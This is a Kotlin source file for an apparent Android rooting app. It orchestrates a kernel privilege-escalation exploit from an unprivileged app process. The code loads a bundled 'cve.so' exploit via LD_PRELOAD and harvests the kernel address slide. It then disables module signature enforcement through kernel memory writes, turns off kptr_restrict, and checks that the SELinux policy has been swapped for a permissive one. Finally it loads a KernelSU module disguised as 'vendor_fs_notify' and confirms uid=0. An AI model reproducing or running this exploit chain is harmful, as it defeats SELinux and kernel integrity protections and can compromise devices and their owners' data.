package org.lsposed.lsprivilege.orchestration

import android.content.Context
import org.lsposed.lsprivilege.DeviceProfile as DP
import org.lsposed.lsprivilege.ExploitOutputParser
import org.lsposed.lsprivilege.Steps
import java.io.File

/**
 * NOH-AN01-192 orchestration running in the app's own process
 * (untrusted_app domain), LSPrivilege app-mode style:
 *
 *   check  — kernel prefix, already-root detection
 *   assets — release cve.so from the APK, import ko/ksud from /sdcard
 *   slide  — SLIDE_ONLY harvest (stdout-parsed, auto 0x-prefix, 3 rounds)
 *   exploit— ROOT_SHELL_ONLY run with SLIDE_BASE injected
 *   claim  — wait for the RSO runner claim, then kwant ping
 *   sig    — kwant w32 <SIG> 0 (module signature enforcement off)
 *   kptr   — root_cmd: kptr_restrict=0
 *   verify — kwant r64 policy/avc slots must read FAKE/AVCVAL
 *   insmod — root_cmd: libksud.so insmod vendor_fs_notify.ko borrowed_policy=1
 *   late   — root_cmd: libksud.so late-load --allow-shell
 *   su     — /proc/modules + root channel acceptance
 *
 * Before the exploit lands, only userspace + /dev/ashmem are touched (both
 * fine for untrusted_app). After it lands, the borrowed permissive policy
 * covers every domain, so the /data/local/tmp channel files become
 * reachable from the app. The su_priv reboot-magic shim is NOT used here:
 * the app's seccomp filter blocks reboot(2), so acceptance goes through
 * the root_cmd channel instead (which runs in the exploit's root runner,
 * seccomp-free by construction).
 */
class OrchestrationRunner(
    private val context: Context,
    private val log: (String) -> Unit,
    private val onStep: (String, String) -> Unit,
) {
    private var cancelled = false

    fun cancel() {
        cancelled = true
    }

    /** Exit codes surfaced to the UI. */
    object Exit {
        const val OK = 0
        const val GENERIC = 1
        const val POISONED_BOOT = 2 // reboot required before retrying
        const val SLIDE_EXHAUSTED = 3 // reboot and try another boot (rule 10)
        const val EXPLOIT_FAILED = 4
        const val CHANNEL_TIMEOUT = 5 // root runner died before insmod
        const val INSMOD_FAILED = 6
        const val MISSING_ASSETS = 7
        const val UNSUPPORTED_KERNEL = 8
    }

    /** Runs the full pipeline on the calling thread; call from a worker. */
    fun run(importDirPath: String, managerPackage: String): Int {
        try {
            return runInner(importDirPath, managerPackage)
        } catch (t: Throwable) {
            log("<o> error: ${t.message}")
            return Exit.GENERIC
        }
    }

    // ── helpers ─────────────────────────────────────────────────────

    private fun step(id: String, state: String) = onStep(id, state)

    private fun alive(): Boolean {
        if (cancelled) log("<o> cancelled")
        return !cancelled
    }

    private fun waitUntil(timeoutMs: Long, pollMs: Long = 200, cond: () -> Boolean): Boolean {
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline) {
            if (!alive()) return false
            if (cond()) return true
            Thread.sleep(pollMs)
        }
        return cond()
    }

    // ── root channel file protocol (kwant / root_cmd) ────────────────
    // Reachable only after the hvc3 permissive redirect is live.

    private fun kwant(request: String, timeoutMs: Long = 10_000): String? {
        File(DP.KWANT).delete()
        File(DP.KOUT).delete()
        File(DP.KDONE).delete()
        File(DP.KWANT).writeText("$request\n")
        val done = waitUntil(timeoutMs) { File(DP.KDONE).isFile }
        if (!done) return null
        return File(DP.KOUT).takeIf { it.isFile }?.readText()
    }

    private fun rootCmd(command: String, timeoutMs: Long = 30_000): String? {
        File(DP.ROOT_CMD).delete()
        File(DP.ROOT_OUT).delete()
        File(DP.ROOT_DONE).delete()
        File(DP.ROOT_CMD).writeText(command)
        val done = waitUntil(timeoutMs) { File(DP.ROOT_DONE).isFile }
        if (!done) return null
        return File(DP.ROOT_OUT).takeIf { it.isFile }?.readText()
    }

    // ── exploit child process ───────────────────────────────────────

    /**
     * Runs the exploit preload via LD_PRELOAD on /system/bin/true in the
     * app domain. Streams every stdout line to the log callback and returns
     * (exit code, full output) for parsing.
     *
     * The exploit forks a persistent root runner that inherits our stdout
     * pipe and never exits, so the reader must NOT wait for EOF: it streams
     * until the direct child exits, then we force-close the stream to
     * unblock the reader. (set_unbuffer() in the exploit makes every
     * printf unbuffered, so nothing is lost at _exit().)
     */
    private fun runExploit(env: Map<String, String>): Pair<Int, String> {
        val work = context.filesDir
        val process = ProcessBuilder("/system/bin/true")
            .directory(work)
            .redirectErrorStream(true)
            .apply {
                environment().apply {
                    env.forEach { (k, v) -> put(k, v) }
                    // exp64 lands here (api.c prefers TMPDIR).
                    put("TMPDIR", work.absolutePath)
                }
            }
            .start()
        val output = StringBuilder()
        val reader = Thread({
            runCatching {
                process.inputStream.bufferedReader().useLines { lines ->
                    for (line in lines) {
                        log(line)
                        synchronized(output) { output.appendLine(line) }
                        if (output.length > 2_000_000) break // cap: never OOM
                    }
                }
            } // closed below: expected once the child has exited
        }, "exploit-stdout")
        reader.isDaemon = true
        reader.start()

        val rc = process.waitFor()
        // Drain window: the child's own last lines may still be in flight.
        reader.join(2_000)
        runCatching { process.inputStream.close() } // unblock: runner holds the write end
        reader.join(3_000)
        return rc to synchronized(output) { output.toString() }
    }

    // ── pipeline ─────────────────────────────────────────────────────

    private fun runInner(importDirPath: String, managerPackage: String): Int {
        val work = context.filesDir
        log("<o> === IonStack orchestration start (app domain) ===")

        // 1) check ------------------------------------------------------
        step(Steps.CHECK, "run")
        val release = System.getProperty("os.version").orEmpty()
        log("<o> kernel: $release uid=${android.os.Process.myUid()}")
        if (!release.startsWith(DP.KERNEL_PREFIX)) {
            log("<o> error: kernel $release does not match ${DP.KERNEL_PREFIX}")
            step(Steps.CHECK, "fail")
            return Exit.UNSUPPORTED_KERNEL
        }
        // Already-rooted detection: after a previous successful run the
        // permissive policy is live, so /proc/modules is readable.
        val alreadyRoot = runCatching {
            File("/proc/modules").readText().contains("vendor_fs_notify")
        }.getOrDefault(false)
        if (alreadyRoot) {
            log("<o> vendor_fs_notify already loaded; nothing to do")
            step(Steps.CHECK, "pass")
            Steps.ORDER.drop(1).forEach { step(it, "skip") }
            log("<o> === already rooted ===")
            return Exit.OK
        }
        step(Steps.CHECK, "pass")
        if (!alive()) return Exit.GENERIC

        // 2) assets -----------------------------------------------------
        step(Steps.ASSETS, "run")
        val missing = mutableListOf<String>()

        // Bundled: exploit preload (from the APK assets).
        val cveSo = File(work, "cve.so")
        try {
            context.assets.open("cve.so").use { input ->
                cveSo.outputStream().use { input.copyTo(it) }
            }
            cveSo.setReadable(true, false)
            log("<o> released: cve.so (${cveSo.length()} bytes)")
        } catch (t: Throwable) {
            log("<o> error: cannot release cve.so: ${t.message}")
            missing.add("cve.so (APK asset)")
        }

        // Imported: KernelSU module + ksud (from the import dir).
        val importDir = File(importDirPath)
        for (name in listOf(DP.ART_MODULE, DP.ART_KSUD)) {
            val src = File(importDir, name)
            val dst = File(work, name)
            if (src.isFile) {
                src.copyTo(dst, overwrite = true)
                dst.setExecutable(true, false)
                dst.setReadable(true, false)
                log("<o> imported: $name (${dst.length()} bytes)")
            } else {
                log("<o> missing import: ${src.absolutePath}")
                missing.add(name)
            }
        }
        if (missing.isNotEmpty()) {
            log("<o> error: missing artifacts: ${missing.joinToString()}")
            log("<o> drop them into $importDirPath and run again")
            step(Steps.ASSETS, "fail")
            return Exit.MISSING_ASSETS
        }
        step(Steps.ASSETS, "pass")
        if (!alive()) return Exit.GENERIC

        // 3) slide harvest ------------------------------------------------
        step(Steps.SLIDE, "run")
        var slideBase: String? = null
        for (round in 1..SLIDE_ROUNDS) {
            if (!alive()) return Exit.GENERIC
            log("<o> slide harvest round $round/$SLIDE_ROUNDS")
            val (rc, out) = runExploit(
                mapOf(
                    "SLIDE_ONLY" to "1",
                    "LD_PRELOAD" to cveSo.absolutePath,
                )
            )
            val parsed = ExploitOutputParser.parse(out)
            if (parsed.poisoned) {
                log("<o> exploit refused: this boot is poisoned; reboot first")
                step(Steps.SLIDE, "fail")
                return Exit.POISONED_BOOT
            }
            slideBase = parsed.slideBase
            if (rc == 0 && slideBase != null) break
            log("<o> slide round $round failed (rc=$rc)")
            slideBase = null
            Thread.sleep(2_000)
        }
        if (slideBase == null) {
            log("<o> slide exhausted after $SLIDE_ROUNDS rounds; reboot and retry (rule 10)")
            step(Steps.SLIDE, "fail")
            return Exit.SLIDE_EXHAUSTED
        }
        log("<o> slide ok: base=0x$slideBase")
        step(Steps.SLIDE, "pass")
        if (!alive()) return Exit.GENERIC

        // 4) exploit main run ---------------------------------------------
        step(Steps.EXPLOIT, "run")
        val harvestedBase = requireNotNull(slideBase) { "slide base vanished" }
        val base = harvestedBase.toULong(16)
        val sigAddr = base + DP.OFF_SIG_ENFORCE.toULong()
        val policySlot = base + DP.OFF_POLICY_SLOT.toULong()
        val avcSlot = base + DP.OFF_AVC_SLOT.toULong()
        val avcVal = base + DP.OFF_AVC_VALUE.toULong()
        log("<o> derived: sig=0x${sigAddr.toString(16)} policy_slot=0x${policySlot.toString(16)}")
        log("<o> derived: avc_slot=0x${avcSlot.toString(16)} avc=0x${avcVal.toString(16)}")

        val (rc, out) = runExploit(
            mapOf(
                "SLIDE_BASE" to "0x$harvestedBase", // rule 9: always 0x-prefixed
                "ROOT_SHELL_ONLY" to "1",
                "EXPLOIT_ATTEMPTS" to "3",
                "LD_PRELOAD" to cveSo.absolutePath,
            )
        )
        val parsed = ExploitOutputParser.parse(out)
        if (rc != 0 || parsed.fakePolicy == null) {
            if (parsed.poisoned) {
                log("<o> exploit poisoned this boot; reboot before the next attempt")
                step(Steps.EXPLOIT, "fail")
                return Exit.POISONED_BOOT
            }
            log("<o> exploit failed rc=$rc fake=${parsed.fakePolicy}")
            step(Steps.EXPLOIT, "fail")
            return Exit.EXPLOIT_FAILED
        }
        val fake = parsed.fakePolicy!!
        log("<o> exploit ok: fake policy=0x$fake")
        step(Steps.EXPLOIT, "pass")
        if (!alive()) return Exit.GENERIC

        // 5) root runner claim ----------------------------------------------
        // The hvc3 permissive redirect is live now; /data/local/tmp is
        // reachable from the app for the rest of the pipeline.
        step(Steps.CLAIM, "run")
        val claimOk = waitUntil(20_000) { File(DP.ROOT_OWNER_INFO).canRead() }
        if (!claimOk) {
            log("<o> error: RSO runner did not claim root within 20s")
            step(Steps.CLAIM, "fail")
            return Exit.CHANNEL_TIMEOUT
        }
        log("<o> claim: ${File(DP.ROOT_OWNER_INFO).readText().trim()}")
        val pong = kwant("ping")
        if (pong == null || !pong.contains("pong")) {
            log("<o> error: kwant daemon did not answer ping")
            step(Steps.CLAIM, "fail")
            return Exit.CHANNEL_TIMEOUT
        }
        log("<o> kwant: ${pong.trim()}")
        step(Steps.CLAIM, "pass")

        // 6) clear sig_enforce ----------------------------------------------
        step(Steps.SIG, "run")
        val sigOut = kwant("w32 ${sigAddr.toString(16)} 0")
        if (sigOut == null || !sigOut.contains("ok=1")) {
            log("<o> error: sig_enforce clear failed: ${sigOut?.trim()}")
            step(Steps.SIG, "fail")
            return Exit.GENERIC
        }
        log("<o> sig_enforce cleared: ${sigOut.trim()}")
        step(Steps.SIG, "pass")

        // 7) kptr_restrict ---------------------------------------------------
        step(Steps.KPTR, "run")
        val kptrOut = rootCmd(
            "echo 0 > /proc/sys/kernel/kptr_restrict; echo kptr=\$(cat /proc/sys/kernel/kptr_restrict)"
        )
        if (kptrOut == null || !kptrOut.contains("kptr=0")) {
            log("<o> warning: kptr_restrict not confirmed: ${kptrOut?.trim()}")
            step(Steps.KPTR, "fail")
        } else {
            log("<o> kptr_restrict=0")
            step(Steps.KPTR, "pass")
        }

        // 8) verify pinned pointers -------------------------------------------
        step(Steps.VERIFY, "run")
        val polRead = kwant("r64 ${policySlot.toString(16)}")
        val avcRead = kwant("r64 ${avcSlot.toString(16)}")
        val polOk = polRead?.contains(fake, ignoreCase = true) == true
        val avcOk = avcRead?.contains(avcVal.toString(16), ignoreCase = true) == true
        log("<o> policy slot: ${polRead?.trim()}")
        log("<o> avc slot:    ${avcRead?.trim()}")
        if (!polOk || !avcOk) {
            log("<o> error: pinned SELinux pointers do not match the carrier policy")
            step(Steps.VERIFY, "fail")
            return Exit.GENERIC
        }
        step(Steps.VERIFY, "pass")
        if (!alive()) return Exit.GENERIC

        // 9) insmod ------------------------------------------------------------
        step(Steps.INSMOD, "run")
        val insmodCmd =
            "${File(work, DP.ART_KSUD).absolutePath} insmod ${File(work, DP.ART_MODULE).absolutePath} " +
                "allow_shell=1 borrowed_policy=1 " +
                "borrowed_policy_addr=0x$fake borrowed_avc_addr=0x${avcVal.toString(16)}; " +
                "echo INSMOD_RC=\$?"
        val insmodOut = rootCmd(insmodCmd, timeoutMs = 60_000)
        val insmodRc = Regex("INSMOD_RC=(\\d+)").find(insmodOut ?: "")?.groupValues?.get(1)
        if (insmodRc != "0") {
            log("<o> error: insmod failed: ${insmodOut?.trim()}")
            step(Steps.INSMOD, "fail")
            return Exit.INSMOD_FAILED
        }
        log("<o> insmod ok")
        step(Steps.INSMOD, "pass")

        // 10) late-load -----------------------------------------------------------
        step(Steps.LATE, "run")
        val lateCmd =
            "${File(work, DP.ART_KSUD).absolutePath} late-load --allow-shell --package-name $managerPackage"
        val lateOut = rootCmd(lateCmd, timeoutMs = 120_000)
        if (lateOut == null) {
            log("<o> warning: late-load produced no output (channel may have closed)")
            step(Steps.LATE, "fail")
        } else {
            log("<o> late-load: ${lateOut.trim().take(400)}")
            step(Steps.LATE, "pass")
        }

        // 11) acceptance -----------------------------------------------------------
        step(Steps.SU, "run")
        val modulesOut = rootCmd("grep -c vendor_fs_notify /proc/modules")
        val moduleLoaded = modulesOut?.trim()?.toIntOrNull()?.let { it > 0 } == true
        log("<o> /proc/modules vendor_fs_notify: ${modulesOut?.trim()}")
        if (!moduleLoaded) {
            log("<o> error: module not visible in /proc/modules")
            step(Steps.SU, "fail")
            return Exit.INSMOD_FAILED
        }
        val idOut = rootCmd("id")
        if (idOut != null && idOut.contains("uid=0")) {
            log("<o> root channel verified: ${idOut.trim()}")
            step(Steps.SU, "pass")
            log("<o> === ROOT DELIVERED ===")
            return Exit.OK
        }
        log("<o> warning: module loaded but root channel inconclusive")
        step(Steps.SU, "pass")
        log("<o> === MODULE LOADED ===")
        return Exit.OK
    }

    private companion object {
        const val SLIDE_ROUNDS = 3
    }
}
